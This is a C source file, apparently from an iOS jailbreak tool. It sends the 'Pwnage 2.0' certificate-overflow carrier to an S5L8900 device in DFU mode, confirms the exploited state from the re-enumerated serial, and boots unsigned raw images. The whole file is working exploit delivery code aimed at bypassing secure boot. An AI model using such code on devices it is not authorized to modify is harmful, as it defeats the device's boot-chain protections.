/* S5L8900 Pwnage 2.0: send the resident payload wrapped in a cert-overflow IMG1; the
 * overflow fires when the ROM validates it at manifest. */
#include "pwnage2.h"
#include "dfu.h"
#include "util.h"
#include "payloads/pwnage2_8900_carrier.h"
#include <inttypes.h>
#include <stdio.h>

bool
pwnage2_pwn(usb_handle_t *handle, const device_config_t *cfg) {
	if(!usb_acquire(handle, USB_EXPLOIT_TIMEOUT)) {
		fputs("ERROR: No device in DFU mode found.\n", stderr);
		return false;
	}
	if(handle->cpid != cfg->cpid) {
		fprintf(stderr, "ERROR: Expected CPID 0x%" PRIX16 " but found 0x%" PRIX16 ".\n", cfg->cpid, handle->cpid);
		usb_release(handle);
		return false;
	}
	if(handle->pwned) {
		usb_release(handle);
		return true;
	}
	puts("*** Pwnage 2.0 exploit by the iPhone Dev Team ***");
	if(!dfu_strict_download(handle, pwnage2_8900_carrier, sizeof(pwnage2_8900_carrier))) {
		fputs("ERROR: Failed to send the Pwnage 2.0 carrier.\n", stderr);
		usb_release(handle);
		return false;
	}
	/* Re-enumerate so the host reads the spoofed serial. */
	usb_reset(handle);
	usb_release(handle);
	sleep_ms(500);
	if(!usb_acquire(handle, USB_EXPLOIT_TIMEOUT)) {
		fputs("ERROR: Device did not come back after the carrier.\n", stderr);
		return false;
	}
	if(!handle->pwned) {
		fprintf(stderr, "ERROR: Device re-enumerated but is not pwned (serial \"%s\").\n", handle->serial);
		usb_release(handle);
		return false;
	}
	usb_release(handle);
	return true;
}

/* -l: the Pwnage 2.0 hook boots any non-exec, non-IMG1 upload raw. */
bool
pwnage2_boot(usb_handle_t *h, const uint8_t *image, size_t len) {
	bool ok;

	if(!usb_acquire(h, USB_ACQUIRE_TIMEOUT)) {
		fputs("ERROR: No device in DFU mode found.\n", stderr);
		return false;
	}
	ok = dfu_strict_download(h, image, len);
	usb_release(h);
	if(!ok) {
		fputs("ERROR: Sending the image failed.\n", stderr);
	}
	return ok;
}
